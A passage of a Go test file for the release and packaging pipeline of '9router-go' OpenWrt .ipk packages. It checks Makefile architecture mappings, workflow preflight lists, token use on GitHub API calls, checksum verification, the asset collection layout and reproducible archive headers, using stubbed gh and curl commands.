	if m == nil {
		t.Fatalf("%s has no `for asset in …` preflight list; the release job then verifies no binaries before cutting a tag", gatewayReleaseWorkflowPath)
	}
	return strings.Fields(m[1])
}

// isLocalBuildPath is the caller's own binary, which the release-asset checks
// deliberately do not judge — the same carve-out the ipk-bins recipe makes.
func isLocalBuildPath(suffix string) bool {
	return strings.HasPrefix(suffix, "/") || strings.HasPrefix(suffix, "dist/") ||
		strings.HasPrefix(suffix, "./")
}

// ipkArchSuffixes returns the right-hand side of every IPK_ARCHES entry in the
// Makefile — the release asset suffix `make ipk-bins` turns into a download
// URL. Continuation lines are joined first, because the default list spans
// three. A local path (/*, dist/*, ./*) is returned as-is: it is the caller's
// own build, which the release-asset checks deliberately do not judge, the
// same carve-out the ipk-bins recipe makes.
func ipkArchSuffixes(t *testing.T) []string {
	t.Helper()
	body, err := os.ReadFile(makefilePath)
	if err != nil {
		t.Fatalf("read Makefile: %v", err)
	}
	var suffixes []string
	for _, line := range strings.Split(strings.ReplaceAll(string(body), "\\\n", " "), "\n") {
		name, value, ok := strings.Cut(line, "=")
		if !ok {
			continue
		}
		if strings.TrimRight(strings.TrimSpace(name), " ?:") != "IPK_ARCHES" {
			continue
		}
		for _, entry := range strings.Fields(value) {
			if _, suffix, ok := strings.Cut(entry, "="); ok && suffix != "" {
				suffixes = append(suffixes, suffix)
			}
		}
	}
	if len(suffixes) == 0 {
		t.Fatal("no IPK_ARCHES entries in the Makefile; the default mapping is what this test pins")
	}
	return suffixes
}

func TestReleaseAssetNamesDocumentsTheContract(t *testing.T) {
	suffixes := ipkArchSuffixes(t)
	for _, suffix := range suffixes {
		if strings.ContainsAny(suffix, ":") ||
			(strings.Contains(suffix, "/") &&
				!strings.HasPrefix(suffix, "/") &&
				!strings.HasPrefix(suffix, "dist/") &&
				!strings.HasPrefix(suffix, "./")) {
			t.Errorf("IPK_ARCHES suffix %q is not a release asset name: make ipk-bins "+
				"builds .../releases/download/v$(VERSION)/9router-go-%s from it",
				suffix, suffix)
		}
	}
	if _, err := os.ReadFile(releaseAssetDocPath); err != nil {
		t.Fatalf("release asset list missing at %s: %v", releaseAssetDocPath, err)
	}
	body, err := os.ReadFile(releaseAssetDocPath)
	if err != nil {
		t.Fatalf("read %s: %v", releaseAssetDocPath, err)
	}
	for _, want := range []string{"9router-go-linux-amd64", "9router-go-linux-arm64"} {
		if !strings.Contains(string(body), want) {
			t.Errorf("%s no longer lists %q, the asset make ipk-bins downloads", releaseAssetDocPath, want)
		}
	}
	// The other edge: an asset name the Makefile maps but the release does not
	// publish is the same 404 one level later, where the failure arrives as a
	// download that names neither the asset nor the tag. A local path is the
	// caller's own build and stays exempt.
	for _, suffix := range suffixes {
		if isLocalBuildPath(suffix) {
			continue
		}
		if !strings.Contains(string(body), "9router-go-"+suffix) {
			t.Errorf("IPK_ARCHES names asset %q, which docs/RELEASE-ASSETS.md "+
				"does not list as published: the download 404s", suffix)
		}
	}

	// Third copy, and the one with no gate: gateway-release.yml's release
	// preflight verifies its own hardcoded pair of binaries before it cuts a
	// release tag. Adding an asset to IPK_ARCHES — or renaming one — leaves
	// that list naming the previous pair: the preflight then reports both
	// present for a release whose new asset is missing, the tag is cut, and
	// the release download fails at the last step with no assets. The list
	// must equal the deduplicated suffixes the Makefile maps, so the two drift
	// directions both fail and both name the drift.
	preflight := gatewayPreflightAssets(t)
	want := map[string]bool{}
	for _, suffix := range suffixes {
		if isLocalBuildPath(suffix) {
			continue
		}
		want["9router-go-"+suffix] = true
	}
	if len(want) == 0 {
		t.Fatalf("no release asset suffix in the Makefile for the preflight list to verify")
	}
	got := map[string]bool{}
	for _, asset := range preflight {
		got[asset] = true
	}
	for _, suffix := range suffixes {
		if isLocalBuildPath(suffix) {
			continue
		}
		asset := "9router-go-" + suffix
		if !got[asset] {
			t.Errorf("%s's release preflight does not verify %s, which IPK_ARCHES "+
				"packages: a release missing that binary passes the preflight and "+
				"the download 404s", gatewayReleaseWorkflowPath, asset)
		}
	}
	for _, asset := range preflight {
		if !want[asset] {
			t.Errorf("%s's release preflight verifies %s, which IPK_ARCHES does not "+
				"package: the check certifies a binary no package needs while the "+
				"packaged ones go unverified", gatewayReleaseWorkflowPath, asset)
		}
	}
}

// TestIpkArchArgsReadsTheSameRightHandSideTheShellReads pins the split
// IPK_ARCH_ARGS makes out of an IPK_ARCHES entry. `make -n ipk` prints the
// `-arch` list tools/ipkbuild receives; ipk-bins reads the same entry's
// right-hand side with `${pair#*=}` — the first '='. IPK_ARCH_ARGS once split
// on every '=' (`$(word 2,$(subst =, ,…))`), which answered with the segment
// between an entry's first and second one: `x86_64=dist=a/b` was judged by its
// `dist` and handed to ipkbuild as `x86_64=dist/ipk-bin/dist` while the shell
// read the operator's whole value and refused it. Both parsers have to read
// the same value out of the same entry, so the dry run's -arch value carries
// the entry's right-hand side whole unless it is a bare asset suffix — the one
// shape the Makefile rewrites to the download cache.
func TestIpkArchArgsReadsTheSameRightHandSideTheShellReads(t *testing.T) {
	for _, tc := range []struct {
		name  string
		entry string
		want  string
	}{
		{"an equals-carrying path is handed on whole", "x86_64=dist=a/b", "x86_64=dist=a/b"},
		{"a path under a valid prefix keeps its equals", "x86_64=dist/bin=a", "x86_64=dist/bin=a"},
		{"an absolute path keeps its equals", "x86_64=/tmp/bin=v1", "x86_64=/tmp/bin=v1"},
		{"a bare asset suffix is rewritten to the cache path", "x86_64=linux-amd64", "x86_64=dist/ipk-bin/linux-amd64"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			args := makeDryRunArchArgs(t, tc.entry)
			if len(args) != 1 {
				t.Fatalf("make -n ipk IPK_ARCHES=%s hands %d -arch values (%v), want 1",
					tc.entry, len(args), args)
			}
			if args[0] != tc.want {
				t.Errorf("-arch value is %q, want %q: IPK_ARCH_ARGS and ipk-bins read "+
					"different right-hand sides out of %q", args[0], tc.want, tc.entry)
			}
		})
	}
}

// makeDryRunArchArgs copies the shipped Makefile into a temp tree and runs
// `make -n ipk` there with one IPK_ARCHES entry, returning the -arch values the
// dry run hands tools/ipkbuild. Only the recipes are printed, so the tree needs
// neither the downloads nor the Go tree; the VERSION file travels along so the
// run does not fall back to `git describe` on an untagged tree.
func makeDryRunArchArgs(t *testing.T, entry string) []string {
	t.Helper()
	tree := t.TempDir()
	body, err := os.ReadFile(makefilePath)
	if err != nil {
		t.Fatalf("read Makefile: %v", err)
	}
	if err := os.WriteFile(filepath.Join(tree, "Makefile"), body, 0o644); err != nil {
		t.Fatalf("write Makefile: %v", err)
	}
	if v, err := os.ReadFile(filepath.Join("..", "..", "VERSION")); err == nil {
		if err := os.WriteFile(filepath.Join(tree, "VERSION"), v, 0o644); err != nil {
			t.Fatalf("write VERSION: %v", err)
		}
	}
	cmd := exec.Command("make", "-n", "ipk", "IPK_ARCHES="+entry)
	cmd.Dir = tree
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("make -n ipk IPK_ARCHES=%s: %v\n%s", entry, err, out)
	}
	var args []string
	for _, m := range regexp.MustCompile(`-arch (\S+)`).FindAllStringSubmatch(string(out), -1) {
		args = append(args, m[1])
	}
	return args
}

// The release probe is the one place a workflow calls the GitHub API itself
// instead of through `gh`. An unauthenticated call is capped at 60 requests an
// hour per runner IP, and that IP is shared behind a NAT: a 403 then fails the
// release path with "no luqman-v1/9router-go release tagged X" about a release
// that exists, while the job already holds secrets.GITHUB_TOKEN. Every curl
// that reaches api.github.com has to carry that token.
func TestApiCurlStepsCarryAToken(t *testing.T) {
	workflows, err := filepath.Glob(filepath.Join("..", "..", ".github", "workflows", "*.yml"))
	if err != nil {
		t.Fatalf("glob workflows: %v", err)
	}
	if len(workflows) == 0 {
		t.Fatal("no workflows found; the release probe this guards lives in one of them")
	}

	// A step is a six-space-indented list item under `steps:`; its `env:` block
	// is indented deeper, so it lands inside the same chunk.
	checked := 0
	for _, wf := range workflows {
		body, err := os.ReadFile(wf)
		if err != nil {
			t.Fatalf("read %s: %v", wf, err)
		}
		for _, step := range strings.Split(string(body), "\n      - ") {
			if !strings.Contains(step, "curl") || !strings.Contains(step, "api.github.com") {
				continue
			}
			checked++
			if !strings.Contains(step, "GH_TOKEN") {
				t.Errorf("%s calls api.github.com with curl and no token: the "+
					"unauthenticated limit is 60/hour per runner IP shared behind "+
					"NAT, so a 403 fails a release naming a release that exists:\n%s",
					wf, step)
			}
		}
	}
	if checked == 0 {
		t.Fatal("no api.github.com curl found in any workflow; the release probe this guards is gone")
	}
}

// runCollectScript invokes the release asset collector the publish step calls.
// The helper is shell because it walks the build artifact's directory tree,
// which is where the merged layout lives; the test drives the same script the
// workflow does and skips when no POSIX shell exists.
var collectScriptPath = filepath.Join("..", "..", "scripts", "collect-ipk-assets.sh")

func runCollectScript(t *testing.T, args ...string) (int, string) {
	t.Helper()
	sh := "/bin/sh"
	if _, err := os.Stat(sh); err != nil {
		if p, err := exec.LookPath("sh"); err == nil {
			sh = p
		} else {
			t.Skip("no POSIX shell on PATH")
		}
	}
	cmd := exec.Command(sh, append([]string{collectScriptPath}, args...)...)
	out, err := cmd.CombinedOutput()
	if err != nil {
		var ee *exec.ExitError
		if errors.As(err, &ee) {
			return ee.ExitCode(), string(out)
		}
		t.Fatalf("run %s: %v", collectScriptPath, err)
	}
	return 0, string(out)
}

// writeArchTree lays down one release's <arch>/ directory the way the build
// artifact uploads it: both packages, the feed index and its compressed form.
func writeArchTree(t *testing.T, root, release, arch string) {
	t.Helper()
	dir := filepath.Join(root, release, arch)
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", dir, err)
	}
	for _, name := range []string{
		"9router-go_1.9.18_" + arch + ".ipk",
		"luci-app-9router-go_1.9.18_all.ipk",
		"Packages",
		"Packages.gz",
	} {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(name), 0o644); err != nil {
			t.Fatalf("write %s: %v", name, err)
		}
	}
}

// runChecksumScript invokes the release-checksum helper the ipk-bins recipe
// calls. The helper is shell because it runs between `curl` and `go run
// ./tools/ipkbuild` in the Makefile; the test drives the same script text a
// build does and skips when no POSIX shell exists, like the shell harness.
var checksumScriptPath = filepath.Join("..", "..", "scripts", "verify-release-checksums.sh")

func runChecksumScript(t *testing.T, args ...string) (int, string) {
	t.Helper()
	sh := "/bin/sh"
	if _, err := os.Stat(sh); err != nil {
		if p, err := exec.LookPath("sh"); err == nil {
			sh = p
		} else {
			t.Skip("no POSIX shell on PATH")
		}
	}
	cmd := exec.Command(sh, append([]string{checksumScriptPath}, args...)...)
	out, err := cmd.CombinedOutput()
	if err != nil {
		var ee *exec.ExitError
		if errors.As(err, &ee) {
			return ee.ExitCode(), string(out)
		}
		t.Fatalf("run %s: %v", checksumScriptPath, err)
	}
	return 0, string(out)
}

// The watcher keeps ONE tracker issue. Its lookup was
// `gh issue list --state open --limit 100`, and GitHub returns that window
// newest-first: once the repo passes 100 open issues the tracker - the oldest,
// by construction - falls outside it, EXISTING answers empty and the job opens a
// second "Upstream release available" issue, the duplicate the "one tracker at a
// time" comment claims cannot happen. The stub below models GitHub's own
// pagination semantics (a --limit window versus a title search), so the same
// stub fails on the windowed form and passes on the search form.
func TestUpstreamTrackerLookupIsNotWindowed(t *testing.T) {
	sh := "/bin/bash"
	if _, err := os.Stat(sh); err != nil {
		if p, err := exec.LookPath("bash"); err == nil {
			sh = p
		} else {
			t.Skip("no bash on PATH")
		}
	}
	if _, err := exec.LookPath("jq"); err != nil {
		t.Skip("no jq on PATH; the lookup pipes gh's --json output through it")
	}

	stubs := t.TempDir()
	writeTestFile(t, filepath.Join(stubs, "gh"), ghStub, 0o755)
	writeTestFile(t, filepath.Join(stubs, "curl"), curlStub, 0o755)

	// Both channels behind: a newer stable and a newer prerelease than the
	// packaged versions, which is the state the tracker exists for.
	files := t.TempDir()
	manifest := filepath.Join(files, "version.json")
	packaged := filepath.Join(files, "VERSION")
	writeTestFile(t, manifest, "{\"latestVersion\":\"1.0.0\"}\n", 0o644)
	writeTestFile(t, packaged, "1.0.0\n", 0o644)

	script := filepath.Join("..", "..", "scripts", "upstream-release-check.sh")
	cmd := exec.Command(sh, script, "--dry-run",
		"--tag", "9.9.9", "--tag-exp", "9.9.10",
		"--manifest", manifest, "--packaged", packaged)
	// The stub dir first: a real `gh` on PATH would answer for real. The
	// command runs from this package's directory - the script's own ROOT_DIR
	// is derived from $0, so it cds itself.
	cmd.Env = append(os.Environ(),
		"PATH="+stubs+string(os.PathListSeparator)+os.Getenv("PATH"),
		"GITHUB_REPOSITORY=9router-go/openwrt")
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("run %s: %v\n%s", script, err, out)
	}
	text := string(out)

	if !strings.Contains(text, "would update issue #5") {
		t.Errorf("the lookup did not find the existing tracker (#5, the oldest "+
			"of 120 open issues): a windowed list drops it and the job opens a "+
			"second tracker. Output:\n%s", text)
	}
	if strings.Contains(text, "would open an issue titled") {
		t.Errorf("the watcher would open a SECOND tracker issue, the duplicate "+
			"the one-tracker design rules out. Output:\n%s", text)
	}
	// The stub answers a 64-bit ELF for another machine (riscv64, machine
	// 243): the magic and EI_CLASS half alone passed it, and the tracker then
	// offered a release `make ipk-bins` cannot fetch. e_machine is read beside
	// the class, so each channel defers as pending instead of being reported
	// fetchable, naming the asset and the machine that disagrees.
	if !strings.Contains(text, "-> behind, assets pending") {
		t.Errorf("a release whose 9router-go-linux-amd64 is a 64-bit ELF for "+
			"another machine passed the asset check: the tracker names a version "+
			"make ipk-bins cannot fetch. Output:\n%s", text)
	}
	if !strings.Contains(text, "is a 64-bit ELF for machine 243") {
		t.Errorf("the wrong-machine asset was rejected without naming the "+
			"machine, so the issue cannot tell the reader which binary is "+
			"wrong. Output:\n%s", text)
	}
}

func writeTestFile(t *testing.T, path, body string, mode os.FileMode) {
	t.Helper()
	if err := os.WriteFile(path, []byte(body), mode); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

// free_port() reads an ephemeral port and closes its socket, so nothing
// reserves the port between the read and serve_dir's bind. On a busy host
// another process takes that window and the bind raises OSError - after the
// suite has printed its "serving ... on 127.0.0.1:<port>" line and before the
// first check, with nothing torn down. This binds the port serve_dir is handed,
// the way that other process would, and asserts the serve comes back on a fresh
// one and serves.
func TestServeDirRetriesAPortAnotherProcessHolds(t *testing.T) {
	python, err := exec.LookPath("python3")
	if err != nil {
		t.Skip("no python3 on PATH; the suite is the only QEMU driver")
	}

	held, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("hold a port: %v", err)
	}
	defer held.Close()
	stolen := held.Addr().(*net.TCPAddr).Port

	root := t.TempDir()
	writeMode(t, filepath.Join(root, "gw.ipk"), "ipk-bytes\n", 0o644)

	// The module is imported, not run: main() is guarded by __main__, so the
	// suite's helpers drive without QEMU or an image.
	script := filepath.Join("..", "..", "scripts", "openwrt-vm-test.py")
	prog := strings.Join([]string{
		"import importlib.util, sys, urllib.request",
		`spec = importlib.util.spec_from_file_location("vmtest", sys.argv[1])`,
		"m = importlib.util.module_from_spec(spec)",
		"spec.loader.exec_module(m)",
		"httpd = m.serve_dir(sys.argv[2], int(sys.argv[3]))",
		`print("PORT=%d" % httpd.server_address[1])`,
		`sys.stdout.write(urllib.request.urlopen(`,
		`    "http://127.0.0.1:%d/gw.ipk" % httpd.server_address[1]).read().decode())`,
	}, "\n")
	cmd := exec.Command(python, "-c", prog, script, root, strconv.Itoa(stolen))
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("serve_dir(%d) failed instead of retrying on a fresh port: %v\n%s",
			stolen, err, out)
	}

	// The request log lands on stderr and CombinedOutput interleaves it, so the
	// line carrying the port is found rather than assumed to be the first.
	text := string(out)
	portLine := ""
	for _, line := range strings.Split(text, "\n") {
		if strings.HasPrefix(line, "PORT=") {
			portLine = line
			break
		}
	}
	if portLine == "" {
		t.Fatalf("the tooling case printed no bound port:\n%s", text)
	}
	bound, convErr := strconv.Atoi(strings.TrimPrefix(portLine, "PORT="))
	if convErr != nil {
		t.Fatalf("parse the bound port from %q: %v", portLine, convErr)
	}
	if bound == stolen {
		t.Errorf("serve_dir bound the stolen port %d; another process holds it", stolen)
	}
	if !strings.HasSuffix(text, "ipk-bytes\n") {
		t.Errorf("the retried server did not serve the directory:\n%s", text)
	}
}
func writeMode(t *testing.T, path, body string, mode os.FileMode) {
	t.Helper()
	if err := os.WriteFile(path, []byte(body), mode); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

// ghStub answers the three calls the watcher makes, with GitHub's own
// pagination semantics: `--limit N` returns the newest N, a title search
// returns the match, and neither is the other. The repo carries 120 open
// issues with the tracker as the oldest, so a 100-issue window misses it.
const ghStub = `#!/usr/bin/env bash
set -u
if [ "$1" = "api" ]; then
  case "$2" in
    */releases?per_page=100)
      printf '%s' '[{"tag_name":"v9.9.9","draft":false,"prerelease":false},{"tag_name":"v9.9.10-exp.1","draft":false,"prerelease":true}]'
      ;;
    */releases/tags/*)
      printf '%s' '{"assets":[{"name":"9router-go-linux-amd64","browser_download_url":"https://example.invalid/amd64"},{"name":"9router-go-linux-arm64","browser_download_url":"https://example.invalid/arm64"}]}'
      ;;
    *) echo "stub gh: unhandled api $2" >&2; exit 1 ;;
  esac
  exit 0
fi
if [ "$1" = "issue" ] && [ "$2" = "list" ]; then
  windowed=no
  searched=no
  filter=""
  prev=""
  for a in "$@"; do
    case "$prev" in --limit) windowed=yes ;; esac
    case "$prev" in --jq) filter="$a" ;; esac
    case "$a" in *in:title*) searched=yes ;; esac
    prev="$a"
  done
  if [ "$searched" = yes ]; then
    printf '%s' '[{"number":5,"title":"Upstream release available: 9.9.9 (stable)"}]' | jq -r "$filter"
    exit 0
  fi
  first=21
  if [ "$windowed" = no ]; then first=1; fi
  json="["
  sep=""
  i=120
  while [ "$i" -ge "$first" ]; do
    if [ "$i" -eq 5 ]; then
      title="Upstream release available: 9.9.9 (stable)"
    else
      title="Unrelated issue $i"
    fi
    json="$json$sep{\"number\":$i,\"title\":\"$title\"}"
    sep=","
    i=$((i - 1))
  done
  printf '%s' "$json]" | jq -r "$filter"
  exit 0
fi
echo "stub gh: unhandled $*" >&2
exit 1
`

// curlStub answers the watcher's twenty-byte range request with the first
// bytes of a 64-bit ELF for riscv64 (e_machine 243): right magic and
// EI_CLASS=2, wrong machine — what a ppc64 or riscv64 asset standing in for
// linux-amd64 looks like. The watcher reads e_machine beside the class, so
// this payload is the one the fix exists to reject.
const curlStub = `#!/bin/sh
out=""
prev=""
for a in "$@"; do
  [ "$prev" = "-o" ] && out="$a"
  prev="$a"
done
if [ -z "$out" ]; then echo "stub curl: no -o" >&2; exit 1; fi
printf '\177ELF\002\001\001\000\000\000\000\000\000\000\000\000\003\000\363\000' > "$out"
` // sha256Hex is the digest the release's SHA256SUMS.txt carries, so the test
// The VM workflow's header claims a ~25-minute job, and its boot step is
// bounded at 40 - but the JOB had no timeout-minutes, so a hung harness or
// QEMU step ran to GitHub's 360-minute default and burned six runner hours
// while the concurrency group only cancels a run a newer push supersedes.
// Every job in this workflow states its own bound at the job level, so the
// budget is a property of the job rather than of whichever step remembered to
// set one.
func TestVMWorkflowJobsStateATimeout(t *testing.T) {
	wf := filepath.Join("..", "..", ".github", "workflows", "openwrt-vm-test.yml")
	body, err := os.ReadFile(wf)
	if err != nil {
		t.Fatalf("read %s: %v", wf, err)
	}

	lines := strings.Split(string(body), "\n")
	// isJobHeader reports a two-space-indented `name:` line: a job in `jobs:`,
	// where a job's own keys sit at four spaces.
	isJobHeader := func(line string) bool {
		if !strings.HasPrefix(line, "  ") || strings.HasPrefix(line, "   ") {
			return false
		}
		trimmed := strings.TrimSpace(line)
		return strings.HasSuffix(trimmed, ":") && !strings.Contains(trimmed, " ")
	}

	// The scan starts at `jobs:` so a same-shape key in `on:` or `permissions:`
	// is not mistaken for a job.
	inJobs := false
	jobs := 0
	for i, line := range lines {
		if strings.TrimSpace(line) == "jobs:" {
			inJobs = true
			continue
		}
		if !inJobs || !isJobHeader(line) {
			continue
		}
		jobs++
		jobLevel := false
		for _, jobLine := range lines[i+1:] {
			if isJobHeader(jobLine) {
				break
			}
			// A job's own keys sit at four spaces; a step's timeout-minutes
			// sits deeper and bounds only that step, so a scan that accepted
			// any "timeout-minutes:" would pass on a job whose other steps
			// can still hang for six runner hours.
			if jobLine == "    timeout-minutes:" ||
				strings.HasPrefix(jobLine, "    timeout-minutes: ") {
				jobLevel = true
				break
			}
		}
		if !jobLevel {
			t.Errorf("%s job %s has no job-level timeout-minutes: a hung step "+
				"then runs to the 360-minute default instead of the ~25-minute "+
				"budget the workflow declares", wf, strings.TrimSpace(line))
		}
	}
	if jobs == 0 {
		t.Fatalf("no jobs parsed in %s; the assertion above covered nothing", wf)
	}
}

// sha256Hex is the digest the release's SHA256SUMS.txt carries, so the test
// writes a sums file the same shape upstream publishes.
// The release publish step walks the merged build artifact. Its layout is two
// levels deep — ipkbuild writes <out>/<arch>/ and the workflow passes -out
// dist/ipk/<release> — and the step that shipped globbed one level up, so
// every `v*` tag push ended red at the last step with no release assets. The
// collector walks the real depth; these two cases pin it.
func TestCollectIpkAssets(t *testing.T) {
	src := t.TempDir()
	writeArchTree(t, src, "18.06.9", "x86_64")
	writeArchTree(t, src, "18.06.9", "aarch64_generic")
	// A second release collapses onto the same arch directories: the package
	// bytes do not depend on the OpenWrt release.
	writeArchTree(t, src, "23.05.6", "x86_64")
	dest := filepath.Join(t.TempDir(), "ipk-assets")

	code, out := runCollectScript(t, src, dest)
	if code != 0 {
		t.Fatalf("collector failed (%d): %s", code, out)
	}
	for _, name := range []string{
		"9router-go_1.9.18_x86_64.ipk",
		"luci-app-9router-go_1.9.18_all.ipk",
		"9router-go_1.9.18_aarch64_generic.ipk",
		"Packages.x86_64", "Packages.x86_64.gz",
		"Packages.aarch64_generic", "Packages.aarch64_generic.gz",
	} {
		if _, err := os.Stat(filepath.Join(dest, name)); err != nil {
			t.Errorf("asset %s missing from the collected set: %v", name, err)
		}
	}
	// The duplicate release must not double-collect anything: three .ipk, not
	// six.
	entries, err := os.ReadDir(dest)
	if err != nil {
		t.Fatalf("read dest: %v", err)
	}
	ipks := 0
	for _, e := range entries {
		if !e.IsDir() && filepath.Ext(e.Name()) == ".ipk" {
			ipks++
		}
	}
	if ipks != 3 {
		t.Errorf("collected %d .ipk, want 3 (one per arch, not per release)", ipks)
	}
}

// The one-level layout is what broke every release: the artifact's release
// directories treated as architecture directories. The collector has to
// refuse with the message that names the depth, not degenerate into cp's
// "missing destination file operand" under set -e.
func TestCollectIpkAssetsRefusesTheOneLevelLayout(t *testing.T) {
	src := t.TempDir()
	release := filepath.Join(src, "18.06.9")
	if err := os.MkdirAll(release, 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	for _, name := range []string{
		"9router-go_1.9.18_x86_64.ipk", "luci-app-9router-go_1.9.18_all.ipk",
	} {
		if err := os.WriteFile(filepath.Join(release, name), []byte(name), 0o644); err != nil {
			t.Fatalf("write %s: %v", name, err)
		}
	}
	code, out := runCollectScript(t, src, filepath.Join(t.TempDir(), "ipk-assets"))
	if code == 0 {
		t.Fatalf("collector accepted a one-level layout:\n%s", out)
	}
	if !strings.Contains(out, "<release>/<arch>/") {
		t.Errorf("failure does not name the expected depth:\n%s", out)
	}
}

func sha256Hex(t *testing.T, body []byte) string {
	t.Helper()
	sum := sha256.Sum256(body)
	return hex.EncodeToString(sum[:])
}

func TestVerifyReleaseChecksums(t *testing.T) {
	dir := t.TempDir()
	asset := "9router-go-linux-amd64"
	body := []byte("release-binary-bytes\n")
	file := filepath.Join(dir, asset)
	if err := os.WriteFile(file, body, 0o755); err != nil {
		t.Fatalf("write %s: %v", file, err)
	}
	good := filepath.Join(dir, "SHA256SUMS.txt")
	goodBody := sha256Hex(t, body) + "  " + asset + "\n" +
		"ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff  9router-go-linux-arm64\n"
	if err := os.WriteFile(good, []byte(goodBody), 0o644); err != nil {
		t.Fatalf("write %s: %v", good, err)
	}

	code, out := runChecksumScript(t, good, asset, file)
	if code != 0 {
		t.Fatalf("matching checksum refused: exit %d, output %q", code, out)
	}

	// A truncated or corrupted download must fail naming both sums: this is
	// the case that used to pass silently and ship a broken binary.
	torn := filepath.Join(dir, "torn")
	if err := os.WriteFile(torn, body[:len(body)-4], 0o755); err != nil {
		t.Fatalf("write %s: %v", torn, err)
	}
	code, out = runChecksumScript(t, good, asset, torn)
	if code != 1 || !strings.Contains(out, "checksum mismatch") {
		t.Errorf("torn download: exit %d, output %q; want exit 1 naming the mismatch", code, out)
	}

	// A sums file that names no such asset fails rather than skipping: an
	// asset upstream stopped publishing must not pass unverified.
	empty := filepath.Join(dir, "other-sums.txt")
	if err := os.WriteFile(empty, []byte("deadbeef  some-other-asset\n"), 0o644); err != nil {
		t.Fatalf("write %s: %v", empty, err)
	}
	if code, out = runChecksumScript(t, empty, asset, file); code != 1 ||
		!strings.Contains(out, "names no asset") {
		t.Errorf("sums without the asset: exit %d, output %q; want exit 1 naming the asset", code, out)
	}

	// A missing file fails the same way, so a failed download cannot be
	// mistaken for a verified one.
	missing := filepath.Join(dir, "absent.txt")
	if _, err := os.Stat(missing); err == nil {
		os.Remove(missing)
	}
	if code, out = runChecksumScript(t, missing, asset, file); code != 1 {
		t.Errorf("missing sums file: exit %d, output %q; want exit 1", code, out)
	}

	// Usage errors are distinct from a failed check, so a mis-wired recipe
	// call is diagnosable from the exit code alone.
	if code, out = runChecksumScript(t, good, asset); code != 2 {
		t.Errorf("wrong argument count: exit %d, output %q; want exit 2", code, out)
	}
}

// ------------------------------------------------- reproducibility

// buildDistAt writes the fake binaries with mtime set to unixTime and builds a
// full feed tree, so a determinism case can make two runs differ in exactly
// one dimension: the clock on the input. The mtime a downloaded binary carries
// is whatever the release upload left on it, which is the one build input a
// maintainer cannot control.
func buildDistAt(t *testing.T, unixTime int64) string {
	t.Helper()
	dir := t.TempDir()
	amd := filepath.Join(dir, "linux-amd64")
	arm := filepath.Join(dir, "linux-arm64")
	if err := os.WriteFile(amd, fakeBinary, 0o755); err != nil {
		t.Fatalf("write amd binary: %v", err)
	}
	if err := os.WriteFile(arm, fakeArmBinary, 0o755); err != nil {
		t.Fatalf("write arm binary: %v", err)
	}
	when := time.Unix(unixTime, 0)
	for _, p := range []string{amd, arm} {
		if err := os.Chtimes(p, when, when); err != nil {
			t.Fatalf("set mtime on %s: %v", p, err)
		}
	}
	dist := t.TempDir()
	if err := run("1.9.14", dist, assetsDir(t), "", []archTarget{
		{arch: "x86_64", bin: amd},
		{arch: "aarch64_generic", bin: arm},
	}); err != nil {
		t.Fatalf("ipkbuild run: %v", err)
	}
	return dist
}

// ipkAt reads one built package out of a feed tree.
func ipkAt(t *testing.T, dist, arch string) []byte {
	t.Helper()
	blob, err := os.ReadFile(filepath.Join(dist, arch, "9router-go_1.9.14_"+arch+".ipk"))
	if err != nil {
		t.Fatalf("read %s package: %v", arch, err)
	}
	return blob
}

// feedFiles reads every file of a build tree, so the index is compared too and
// not only the archives it describes.
func feedFiles(t *testing.T, dir string) map[string][]byte {
	t.Helper()
	out := make(map[string][]byte)
	err := filepath.Walk(dir, func(p string, info os.FileInfo, err error) error {
		if err != nil {
			return err
		}
		if info.IsDir() {
			return nil
		}
		rel, err := filepath.Rel(dir, p)
		if err != nil {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		out[filepath.ToSlash(rel)] = b
		return nil
	})
	if err != nil {
		t.Fatalf("walk %s: %v", dir, err)
	}
	return out
}

// assertPinnedHeaders fails if any tar member of the ipk carries state from
// the machine that built it: an mtime other than the pinned epoch, a uid or
// gid, or a user and group name. Each of those is a byte string that differs
// between a CI run and a maintainer's laptop.
func assertPinnedHeaders(t *testing.T, blob []byte, want time.Time) {
	t.Helper()
	zr, err := gzip.NewReader(bytes.NewReader(blob))
	if err != nil {
		t.Fatalf("open ipk: %v", err)
	}
	tr := tar.NewReader(zr)
	for {
		h, err := tr.Next()
		if errors.Is(err, io.EOF) {
			return
		}
		if err != nil {
			t.Fatalf("read ipk member: %v", err)
		}
		if !h.ModTime.Equal(want) {
			t.Errorf("member %s: ModTime %v, want %v", h.Name, h.ModTime, want)
		}
		if h.Uid != 0 || h.Gid != 0 {
			t.Errorf("member %s: uid %d gid %d, want 0 0", h.Name, h.Uid, h.Gid)
		}
		if h.Uname != "" || h.Gname != "" {
			t.Errorf("member %s: uname %q gname %q, want empty", h.Name, h.Uname, h.Gname)
		}
	}
}

// TestIpkIsReproducible is the gate on the published artifact: the same
// package, built twice from the same inputs, must be the same bytes. Without
// it a release asset cannot be re-verified against a local rebuild of the same
// tag, a feed consumer cannot cache, and `diff` between a CI build and a local
// build is noise about the build host rather than about the package.
//
// The header assertions live inside each case because the mtime that differs
// per case is the whole point.
func TestIpkIsReproducible(t *testing.T) {
	for _, tc := range []struct {
		name string
		// same is whether the two streams must be byte-identical.
		same bool
		// pair builds the two streams the case is about.
		pair func(t *testing.T) (first, second []byte)
	}{
		{
			// The one input nobody controls: the download left whatever
			// mtime it liked on the binary, so the archive must not carry
			// it.
			name: "the inputs' on-disk mtimes differ",
			same: true,
			pair: func(t *testing.T) ([]byte, []byte) {
				a := buildDistAt(t, 981173106)
				b := buildDistAt(t, 1731417255)
				// The whole tree, not just the archive: Packages embeds
				// each package's Size and SHA256sum, so a non-deterministic
				// archive surfaces there too.
				fa, fb := feedFiles(t, a), feedFiles(t, b)
				if len(fa) != len(fb) {
					t.Fatalf("build trees differ in file count: %d vs %d", len(fa), len(fb))
				}
				for name, body := range fa {
					if !bytes.Equal(body, fb[name]) {
